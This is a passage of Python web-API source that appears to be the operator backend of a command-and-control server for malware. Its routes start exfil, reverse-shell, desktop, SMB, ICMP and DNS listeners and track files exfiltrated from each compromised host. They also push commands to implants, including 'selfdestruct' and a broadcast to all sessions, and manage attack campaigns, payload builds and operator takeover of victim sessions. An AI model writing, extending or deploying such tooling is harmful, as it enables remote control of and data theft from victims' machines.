    _dbc = await db.get_db()
    db_rows = await _dbc.execute_fetchall(
        "SELECT id, hostname, addr, os_type, user_id, last_seen, transport_via FROM sessions WHERE gate_id = ? ORDER BY last_seen DESC LIMIT 50",
        (gate_id,))
    live_ids = {s["id"] for s in attached}
    for row in (db_rows or []):
        if row["id"] not in live_ids:
            attached.append({
                "id": row["id"],
                "hostname": row.get("hostname") or row["id"][:16],
                "addr": row.get("addr", ""),
                "os": row.get("os_type", ""),
                "user_id": row.get("user_id", ""),
                "last_seen": row.get("last_seen", 0),
                "via": row.get("transport_via", ""),
                "historical": True,
            })

    attached.sort(key=lambda s: s.get("last_seen", 0), reverse=True)
    return {"config": config, "attached_sessions": attached}




@router.post("/gates/{gate_id}/revoke")
async def admin_revoke_gate(gate_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import gate_tokens, gate_token_to_id, get_request_user_id
    gate = None
    gates = await db.get_all_gates()
    for g in gates:
        if g["id"] == gate_id:
            gate = g
            break
    if not gate:
        raise HTTPException(404, "Gate not found")

    token = gate.get("token", "")
    if token:
        gate_tokens.discard(token)
        gate_token_to_id.pop(token, None)

    await db.delete_gate(gate_id)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_revoke_gate",
                     {"gate_id": gate_id, "user_id": gate.get("user_id")})
    from ...webhooks import notify_gate_revoked
    asyncio.ensure_future(notify_gate_revoked(
        gate_id=gate_id,
        gate_name=gate.get("name", ""),
        owner=gate.get("user_id", ""),
    ))
    return {"ok": True, "gate_id": gate_id}




@router.post("/gates/{gate_id}/kill")
async def admin_kill_gate(gate_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import gate_pending_cmds, get_request_user_id
    gate = None
    gates = await db.get_all_gates()
    for g in gates:
        if g["id"] == gate_id:
            gate = g
            break
    if not gate:
        raise HTTPException(404, "Gate not found")

    gate_pending_cmds.setdefault(gate_id, []).append("shutdown")
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_kill_gate",
                     {"gate_id": gate_id, "user_id": gate.get("user_id")})
    return {"ok": True, "gate_id": gate_id, "queued": "shutdown"}




@router.post("/gates/{gate_id}/config")
async def admin_update_gate_config(gate_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import gate_pending_cmds, get_request_user_id
    gate = None
    gates = await db.get_all_gates()
    for g in gates:
        if g["id"] == gate_id:
            gate = g
            break
    if not gate:
        raise HTTPException(404, "Gate not found")

    body = await request_json(request)
    config = body.get("config", {})
    if not config:
        return JSONResponse({"error": "config required"}, 400)

    gate_pending_cmds.setdefault(gate_id, []).append(f"config:{json.dumps(config)}")
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_update_gate_config",
                     {"gate_id": gate_id, "config": config})
    return {"ok": True, "gate_id": gate_id, "queued": "config_update"}




@router.get("/listeners")
async def admin_list_listeners(request: Request):
    await _require_role(request, "support")
    from ...state import active_listeners
    result = []
    for name, info in active_listeners.items():
        task = info.get("task")
        if task and task.done():
            status = "stopped"
        else:
            status = info.get("status", "running")
        result.append({
            "name": name,
            "type": info["type"],
            "port": info["port"],
            "status": status,
        })
    return result




@router.post("/listeners/{name}/stop")
async def admin_stop_listener(name: str, request: Request):
    await _require_role(request, "operator")
    from ...state import active_listeners
    info = active_listeners.get(name)
    if not info:
        raise HTTPException(404, "Listener not found")
    if info.get("status") == "stopped":
        return {"ok": True, "name": name, "already_stopped": True}
    task = info.get("task")
    if task and not task.done():
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
    info["status"] = "stopped"
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_stop_listener",
                     {"name": name, "port": info["port"]})
    return {"ok": True, "name": name}




@router.post("/listeners/{name}/start")
async def admin_start_listener(name: str, request: Request):
    await _require_role(request, "operator")
    from ...state import active_listeners, register_listener
    info = active_listeners.get(name)
    if not info:
        raise HTTPException(404, "Listener not found")
    task = info.get("task")
    if task and not task.done():
        return {"ok": True, "name": name, "already_running": True}

    port = info["port"]
    ltype = info["type"]

    if name == "exfil":
        from ...listeners import start_receiver
        new_task = asyncio.create_task(start_receiver(port))
    elif name == "shell":
        from ...listeners import start_shell_listener
        new_task = asyncio.create_task(start_shell_listener(port))
    elif name == "desktop":
        from ...listeners import start_desktop_listener
        new_task = asyncio.create_task(start_desktop_listener(port))
    elif name == "smb":
        from ...listeners_smb import start_smb_listener
        new_task = asyncio.create_task(start_smb_listener(port=port, http_port=8443))
    elif name == "icmp":
        from ...listeners_icmp import start_icmp_listener
        new_task = asyncio.create_task(start_icmp_listener(http_port=8443))
    elif name == "dns":
        from ...listeners_dns import start_dns_listener
        from ... import server_config
        _dns_cfg = await server_config.get_config()
        new_task = asyncio.create_task(start_dns_listener(port=port, domain=str(_dns_cfg.get("dns_domain") or "c2.example.com"), http_port=8443))
    elif name == "http":
        return {"ok": True, "name": name, "msg": "HTTP listener is managed by the application server"}
    else:
        raise HTTPException(400, f"Unknown listener: {name}")

    register_listener(name, ltype, port, new_task)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_start_listener",
                     {"name": name, "port": port})
    return {"ok": True, "name": name}




@router.get("/sessions/{session_id}")
async def admin_session_detail(session_id: str, request: Request):
    await _require_role(request, "support")
    await log_action(get_request_user_id(request), "admin_view_session",
                     {"session_id": session_id}, session_id=session_id)
    from ...state import (
        shell_sessions, http_sessions_rev, http_pending_cmds, get_exfil_dir as _ged,
    )
    import os

    sess = shell_sessions.get(session_id)
    if not sess:
        raise HTTPException(404, "Session not found")

    uid = getattr(sess, "user_id", None)
    via = getattr(sess, "via", "shell")
    os_type = getattr(sess, "os_type", "")

    pending = 0
    if via == "http":
        raw_sid = http_sessions_rev.get(session_id)
        if raw_sid:
            cmds = http_pending_cmds.get(raw_sid, "")
            pending = len(cmds.strip().split("\n")) if cmds.strip() else 0

    exfil_bytes = 0
    exfil_files = []
    session_dir = _ged() / session_id
    if session_dir.is_dir():
        for root, _dirs, files in os.walk(session_dir):
            for f in files:
                fp = os.path.join(root, f)
                try:
                    sz = os.path.getsize(fp)
                    exfil_bytes += sz
                    exfil_files.append({"name": f, "size": sz})
                except OSError:
                    pass

    parts = session_id.split("_", 2)
    hostname = parts[1] if len(parts) > 1 else ""

    username = None
    if uid:
        u = await db.get_user_by_id(uid)
        username = u["username"] if u else None

    audit = await db.get_audit_log(limit=50, session_id=session_id)
    notes = await db.get_session_notes(session_id)
    commands = await db.get_session_commands(session_id, limit=100)

    taken_over_by = getattr(sess, "taken_over_by", None)
    original_uid = getattr(sess, "original_user_id", None)

    return {
        "id": session_id,
        "addr": sess.addr,
        "hostname": hostname,
        "os": os_type or ("android" if session_id.endswith("_android") else "desktop"),
        "via": via,
        "user_id": uid,
        "username": username,
        "connected_at": sess.connected_at,
        "last_seen": getattr(sess, "last_seen", sess.connected_at),
        "exfil_bytes": exfil_bytes,
        "exfil_files": exfil_files[:100],
        "pending_commands": pending,
        "activity": audit,
        "notes": notes,
        "commands": commands,
        "taken_over_by": taken_over_by,
        "original_user_id": original_uid,
    }




@router.get("/sessions/{session_id}/commands")
async def admin_session_commands(session_id: str, request: Request):
    await _require_role(request, "support")
    limit = int(request.query_params.get("limit", "200"))
    commands = await db.get_session_commands(session_id, limit=min(limit, 500))

    user_cache = {}
    for c in commands:
        uid = c.get("user_id")
        if uid and uid not in user_cache:
            u = await db.get_user_by_id(uid)
            user_cache[uid] = u["username"] if u else None
        c["username"] = user_cache.get(uid)

    return commands




@router.post("/sessions/{session_id}/kill")
async def admin_kill_session(session_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import (
        shell_sessions, close_session, get_request_user_id,
        http_sessions_rev, http_pending_cmds,
    )
    sess = shell_sessions.get(session_id)
    if not sess:
        raise HTTPException(404, "Session not found")

    body = await request_json(request)
    mode = body.get("mode", "drop")
    if mode not in ("soft", "hard", "drop"):
        return JSONResponse({"error": "mode must be 'soft', 'hard', or 'drop'"}, 400)

    admin_id = get_request_user_id(request)

    if mode == "soft":
        sess.done = True if not hasattr(sess.done, 'set') else sess.done
        if hasattr(sess.done, 'set'):
            sess.done.set()

    elif mode == "hard":
        via = getattr(sess, "via", "shell")
        cmd_str = "selfdestruct"
        try:
            if via == "http":
                raw_sid = http_sessions_rev.get(session_id)
                if raw_sid:
                    prev = http_pending_cmds.get(raw_sid, "")
                    http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
            elif via == "exfil":
                sess.writer.write(f"<<<CMD:{cmd_str}>>>\n".encode())
                await sess.writer.drain()
            else:
                sess.writer.write(f"\x01C2:{cmd_str}\n".encode())
                await sess.writer.drain()
        except Exception:
            pass
        await close_session(session_id)

    else:
        await close_session(session_id)

    await log_action(admin_id, "admin_kill_session",
                     {"session_id": session_id, "mode": mode})
    from ...webhooks import notify_session_killed
    asyncio.ensure_future(notify_session_killed(
        session_id=session_id,
        hostname=getattr(sess, "hostname", ""),
        mode=mode,
        owner=getattr(sess, "user_id", ""),
    ))
    return {"ok": True, "killed": session_id, "mode": mode}




@router.post("/sessions/{session_id}/takeover")
async def admin_takeover_session(session_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import shell_sessions, get_request_user_id, broadcast_live
    sess = shell_sessions.get(session_id)
    if not sess:
        raise HTTPException(404, "Session not found")
    admin_id = get_request_user_id(request)
    old_owner = getattr(sess, "user_id", None)

    if getattr(sess, "taken_over_by", None):
        raise HTTPException(409, "Session already taken over")

    sess.original_user_id = old_owner
    sess.taken_over_by = admin_id
    sess.user_id = admin_id

    await log_action(admin_id, "admin_takeover_session",
                     {"session_id": session_id, "from": old_owner})

    from ...webhooks import notify_session_takeover
    asyncio.ensure_future(notify_session_takeover(
        session_id=session_id,
        admin=admin_id,
        hostname=getattr(sess, "hostname", ""),
        prev_owner=old_owner or "",
    ))

    if old_owner:
        await broadcast_live({
            "type": "session_takeover",
            "session_id": session_id,
            "admin_id": admin_id,
            "original_user_id": old_owner,
        })

    return {"ok": True, "session_id": session_id, "previous_owner": old_owner}




@router.post("/sessions/{session_id}/release")
async def admin_release_session(session_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import shell_sessions, get_request_user_id, broadcast_live
    sess = shell_sessions.get(session_id)
    if not sess:
        raise HTTPException(404, "Session not found")

    if not getattr(sess, "taken_over_by", None):
        raise HTTPException(400, "Session is not taken over")

    admin_id = get_request_user_id(request)
    original = getattr(sess, "original_user_id", None)

    sess.user_id = original
    sess.taken_over_by = None
    sess.original_user_id = None

    await log_action(admin_id, "admin_release_session",
                     {"session_id": session_id, "restored_to": original})

    from ...webhooks import notify_session_released
    asyncio.ensure_future(notify_session_released(
        session_id=session_id,
        admin=admin_id,
        restored_to=original or "",
    ))

    if original:
        await broadcast_live({
            "type": "session_released",
            "session_id": session_id,
            "admin_id": admin_id,
            "original_user_id": original,
        })

    return {"ok": True, "session_id": session_id, "restored_to": original}




@router.post("/sessions/{session_id}/reassign")
async def admin_reassign_session(session_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import shell_sessions, get_request_user_id, broadcast_live
    body = await request_json(request)
    target_user_id = (body.get("user_id") or "").strip()
    if not target_user_id:
        return JSONResponse({"error": "user_id required"}, 400)
    sess = shell_sessions.get(session_id)
    if not sess:
        raise HTTPException(404, "Session not found")
    target = await db.get_user_by_id(target_user_id)
    if not target:
        return JSONResponse({"error": "Target user not found"}, 404)
    if not target.get("is_active", True):
        return JSONResponse({"error": "Target user is not active"}, 400)
    admin_id = get_request_user_id(request)
    old_owner = getattr(sess, "user_id", None)
    sess.user_id = target_user_id
    if getattr(sess, "taken_over_by", None):
        sess.taken_over_by = None
        sess.original_user_id = None
    await log_action(admin_id, "admin_reassign_session",
                     {"session_id": session_id, "from": old_owner, "to": target_user_id})
    await broadcast_live({
        "type": "session_reassigned",
        "session_id": session_id,
        "admin_id": admin_id,
        "from_user_id": old_owner,
        "to_user_id": target_user_id,
    })
    return {"ok": True, "session_id": session_id, "from": old_owner, "to": target_user_id}




@router.post("/sessions/{session_id}/watch")
async def admin_watch_session(session_id: str, request: Request):
    await _require_role(request, "operator")
    from ...state import shell_sessions
    if session_id not in shell_sessions:
        raise HTTPException(404, "Session not found")
    await log_action(get_request_user_id(request), "session_watch",
                     {"session_id": session_id}, session_id=session_id)
    return {"ok": True, "session_id": session_id, "ws_url": f"/ws/shell/{session_id}"}




@router.post("/sessions/bulk")
async def admin_bulk_sessions(request: Request):
    await _require_role(request, "operator")
    body = await request_json(request)
    action = body.get("action", "")
    session_ids = body.get("session_ids", [])
    user_id_filter = body.get("user_id")
    command = body.get("command", "")
    args = body.get("args", "")

    from ...state import shell_sessions, close_session, get_request_user_id
    from ...state import http_shell_inputs, http_pending_cmds, exfil_cmd_writers
    admin_id = get_request_user_id(request)

    if user_id_filter:
        session_ids = [
            sid for sid, s in shell_sessions.items()
            if getattr(s, "user_id", None) == user_id_filter
        ]
    if not session_ids and action != "command_all":
        if user_id_filter:
            return {"ok": True, "action": action, "results": [], "msg": "No sessions for user"}
        return JSONResponse({"error": "session_ids list or user_id required"}, 400)

    results = []

    if action == "kill":
        for sid in session_ids:
            if sid in shell_sessions:
                await close_session(sid)
                results.append({"id": sid, "result": "killed"})
            else:
                results.append({"id": sid, "result": "not_found"})
        await log_action(admin_id, "admin_bulk_kill",
                         {"count": len(session_ids), "user_id": user_id_filter})

    elif action == "takeover":
        for sid in session_ids:
            sess = shell_sessions.get(sid)
            if sess:
                if getattr(sess, "taken_over_by", None):
                    results.append({"id": sid, "result": "already_taken_over"})
                else:
                    sess.original_user_id = getattr(sess, "user_id", None)
                    sess.taken_over_by = admin_id
                    sess.user_id = admin_id
                    results.append({"id": sid, "result": "taken_over"})
            else:
                results.append({"id": sid, "result": "not_found"})
        await log_action(admin_id, "admin_bulk_takeover",
                         {"count": len(session_ids), "user_id": user_id_filter})

    elif action == "command" or action == "command_all":
        if not command:
            return JSONResponse({"error": "command required"}, 400)
        targets = session_ids
        if action == "command_all":
            targets = list(shell_sessions.keys())
        for sid in targets:
            sess = shell_sessions.get(sid)
            if not sess:
                results.append({"id": sid, "result": "not_found"})
                continue
            via = getattr(sess, "via", "shell")
            sent = False
            if via == "http":
                from ...state import http_sessions_rev
                hid = http_sessions_rev.get(sid)
                if hid:
                    http_shell_inputs.setdefault(hid, []).append(command)
                    sent = True
            elif via == "exfil":
                addr = getattr(sess, "addr", "")
                w = exfil_cmd_writers.get(addr)
                if w:
                    try:
                        w.write(f"<<<CMD:{command}>>>\n".encode())
                        await w.drain()
                        sent = True
                    except Exception:
                        pass
                if hasattr(sess, "shell_writer") and sess.shell_writer:
                    try:
                        payload = (command + "\n").encode()
                        sess.shell_writer.write(payload)
                        await sess.shell_writer.drain()
                        sent = True
                    except Exception:
                        pass
            else:
                if hasattr(sess, "writer") and sess.writer:
                    try:
                        sess.writer.write((command + "\n").encode())
                        await sess.writer.drain()
                        sent = True
                    except Exception:
                        pass
                hp = http_pending_cmds.get(sid)
                if isinstance(hp, list):
                    hp.append(command)
                    sent = True
            results.append({"id": sid, "result": "sent" if sent else "no_writer"})
            if sent:
                await db.record_session_command(sid, admin_id, command, args)
        scope = "all" if action == "command_all" else (user_id_filter or "selected")
        await log_action(admin_id, "admin_bulk_command",
                         {"command": command, "scope": scope,
                          "count": len(targets), "sent": sum(1 for r in results if r["result"] == "sent")})

    else:
        return JSONResponse({"error": "action must be kill, takeover, command, or command_all"}, 400)

    return {"ok": True, "action": action, "results": results}




@router.post("/sessions/bulk/campaign")
async def admin_bulk_sessions_campaign(request: Request):
    await _require_role(request, "operator")
    from ...state import shell_sessions
    body = await request_json(request)
    campaign_id = body.get("campaign_id", "").strip()
    session_ids = body.get("session_ids", [])
    user_id_filter = body.get("user_id")
    if not campaign_id:
        raise HTTPException(400, "campaign_id is required")

    campaign = await db.get_campaign(campaign_id)
    if not campaign:
        raise HTTPException(404, "Campaign not found")

    # Resolve target session folders
    if session_ids:
        targets = list(session_ids)
    elif user_id_filter:
        targets = [sid for sid, s in shell_sessions.items()
                   if getattr(s, "user_id", None) == user_id_filter]
    else:
        raise HTTPException(400, "session_ids or user_id required")

    database = await db.get_db()
    moved = 0
    for sid in targets:
        res = await database.execute(
            "UPDATE sessions SET campaign_id = ? WHERE id = ?", (campaign_id, sid))
        moved += res.rowcount if hasattr(res, "rowcount") else 1

    await database.commit()
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_bulk_move_campaign",
                     {"campaign_id": campaign_id, "count": moved})
    return {"ok": True, "moved": moved, "campaign_id": campaign_id}




@router.post("/sessions/bulk/reassign")
async def admin_bulk_sessions_reassign(request: Request):
    await _require_role(request, "admin")
    from ...state import shell_sessions
    body = await request_json(request)
    new_user_id = body.get("new_user_id", "").strip()
    session_ids = body.get("session_ids", [])
    user_id_filter = body.get("user_id")
    if not new_user_id:
        raise HTTPException(400, "new_user_id is required")

    new_user = await db.get_user_by_id(new_user_id)
    if not new_user:
        raise HTTPException(404, "Target user not found")

    if session_ids:
        targets = list(session_ids)
    elif user_id_filter:
        targets = [sid for sid, s in shell_sessions.items()
                   if getattr(s, "user_id", None) == user_id_filter]
    else:
        raise HTTPException(400, "session_ids or user_id required")

    database = await db.get_db()
    reassigned = 0
    for sid in targets:
        res = await database.execute(
            "UPDATE sessions SET user_id = ? WHERE id = ?", (new_user_id, sid))
        reassigned += res.rowcount if hasattr(res, "rowcount") else 1
        # Update in-memory session ownership
        sess = shell_sessions.get(sid)
        if sess:
            sess.user_id = new_user_id

    await database.commit()
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_bulk_reassign",
                     {"new_user_id": new_user_id, "count": reassigned})
    return {"ok": True, "reassigned": reassigned, "new_user_id": new_user_id}




@router.get("/campaigns")
async def admin_campaigns(request: Request):
    await _require_role(request, "support")
    campaigns = await db.list_all_campaigns()
    database = await db.get_db()

    results = []
    for c in campaigns:
        cid = c["id"]
        members = await db.get_campaign_members(cid)
        build_rows = await database.execute_fetchall(
            "SELECT COUNT(*) as cnt FROM builds WHERE campaign_id = ?", (cid,))
        session_rows = await database.execute_fetchall(
            "SELECT COUNT(*) as cnt FROM sessions WHERE campaign_id = ?", (cid,))
        creator = await db.get_user_by_id(c["created_by"])

        results.append({
            "id": cid,
            "name": c["name"],
            "description": c.get("description", ""),
            "status": c.get("status", "active"),
            "created_at": c["created_at"],
            "created_by": c["created_by"],
            "creator_username": creator["username"] if creator else None,
            "member_count": len(members),
            "members": members,
            "build_count": build_rows[0]["cnt"] if build_rows else 0,
            "session_count": session_rows[0]["cnt"] if session_rows else 0,
        })
    return results




@router.get("/campaigns/{campaign_id}/stats")
async def admin_campaign_stats(campaign_id: str, request: Request):
    await _require_role(request, "support")
    import os as _os
    from ...state import shell_sessions, get_exfil_dir as _ged

    campaign = await db.get_campaign(campaign_id)
    if not campaign:
        raise HTTPException(404, "Campaign not found")

    database = await db.get_db()

    # Session stats
    sess_rows = await database.execute_fetchall(
        "SELECT id, user_id, last_seen FROM sessions WHERE campaign_id = ?", (campaign_id,))
    session_count = len(sess_rows)
    last_activity = max((r["last_seen"] or 0 for r in sess_rows), default=0)

    # Exfil bytes: walk session dirs for sessions in this campaign
    exfil_bytes = 0
    campaign_session_ids = {r["id"] for r in sess_rows}
    exfil_base = _ged()
    for sid in campaign_session_ids:
        sdir = exfil_base / sid
        if sdir.is_dir():
            for root, _dirs, files in _os.walk(sdir):
                for f in files:
                    try:
                        exfil_bytes += _os.path.getsize(_os.path.join(root, f))
                    except OSError:
                        pass

    # Build count
    build_rows = await database.execute_fetchall(
        "SELECT COUNT(*) as cnt FROM builds WHERE campaign_id = ?", (campaign_id,))
    build_count = build_rows[0]["cnt"] if build_rows else 0

    # Active operators: members with a live session
    members = await db.get_campaign_members(campaign_id)
    member_uids = {m["user_id"] for m in members}
    live_uids = {getattr(s, "user_id", None) for s in shell_sessions.values()}
    active_operators = len(member_uids & live_uids)

    return {
        "campaign_id": campaign_id,
        "session_count": session_count,
        "exfil_bytes": exfil_bytes,
        "active_operators": active_operators,
        "build_count": build_count,
        "last_activity": last_activity or None,
        "member_count": len(members),
    }




@router.post("/campaigns/{campaign_id}/status")
async def admin_campaign_status(campaign_id: str, request: Request):
    await _require_role(request, "operator")
    body = await request_json(request)
    new_status = body.get("status", "")
    if new_status not in ("active", "archived", "closed"):
        return JSONResponse({"error": "status must be active, archived, or closed"}, 400)
    campaign = await db.get_campaign(campaign_id)
    if not campaign:
        raise HTTPException(404, "Campaign not found")
    await db.update_campaign(campaign_id, status=new_status)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_campaign_status",
                     {"campaign_id": campaign_id, "status": new_status,
                      "name": campaign.get("name")})
    return {"ok": True, "campaign_id": campaign_id, "status": new_status}




@router.post("/campaigns/{campaign_id}/members")
async def admin_campaign_add_member(campaign_id: str, request: Request):
    await _require_role(request, "operator")
    body = await request_json(request)
    target_user_id = body.get("user_id", "")
    role = body.get("role", "operator")
    if not target_user_id:
        return JSONResponse({"error": "user_id required"}, 400)
    if role not in ("admin", "operator", "support"):
        return JSONResponse({"error": "role must be admin, operator, or support"}, 400)
    campaign = await db.get_campaign(campaign_id)
    if not campaign:
        raise HTTPException(404, "Campaign not found")
    target = await db.get_user_by_id(target_user_id)
    if not target:
        raise HTTPException(404, "User not found")
    await db.add_campaign_member(campaign_id, target_user_id, role)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_campaign_member_add",
                     {"campaign_id": campaign_id, "target_user": target_user_id, "role": role})
    return {"ok": True}




@router.delete("/campaigns/{campaign_id}/members/{target_user_id}")
async def admin_campaign_remove_member(campaign_id: str, target_user_id: str, request: Request):
    await _require_role(request, "operator")
    campaign = await db.get_campaign(campaign_id)
    if not campaign:
        raise HTTPException(404, "Campaign not found")
    await db.remove_campaign_member(campaign_id, target_user_id)
    admin_id = get_request_user_id(request)
    await log_action(admin_id, "admin_campaign_member_remove",
                     {"campaign_id": campaign_id, "target_user": target_user_id})
    return {"ok": True}


# ── Announcements ──


@router.post("/impersonate/stop")
async def admin_impersonate_stop(request: Request):
    """Return to the account that started impersonating (cookie session)."""
    caller = get_request_user(request)
    if not caller:
        return JSONResponse({"error": "Not authenticated"}, 401)
    actor_id = caller.get("id")
    original = caller.get("impersonated_by")
    if not original:
        return JSONResponse({"error": "Not impersonating"}, 400)

    orig = await db.get_user_by_id(original)
    if not orig:
        return JSONResponse({"error": "Original account no longer exists"}, 404)

    from ...auth import create_access_token, create_refresh_token
    from ...server_config import get_token_expiry
    from ...session_cookie import set_session_cookies
    tv = orig.get("token_version", 1) or 1
    access_exp, refresh_exp = await get_token_expiry()
    tok = create_access_token(orig["id"], orig["role"], token_version=tv, expire=access_exp)
    refresh, jti = create_refresh_token(orig["id"], token_version=tv, expire=refresh_exp)
    await db.store_refresh_token(jti, orig["id"], int(time.time()) + refresh_exp)

    await log_action(original, "admin_impersonate_stop", {"victim": actor_id})
    body = {
        "ok": True,
        "user": {k: v for k, v in orig.items() if k != "password_hash"},
    }
    resp = JSONResponse(body)
    set_session_cookies(request, resp, tok, refresh,
                        access_max_age=access_exp, refresh_max_age=refresh_exp)
    return resp
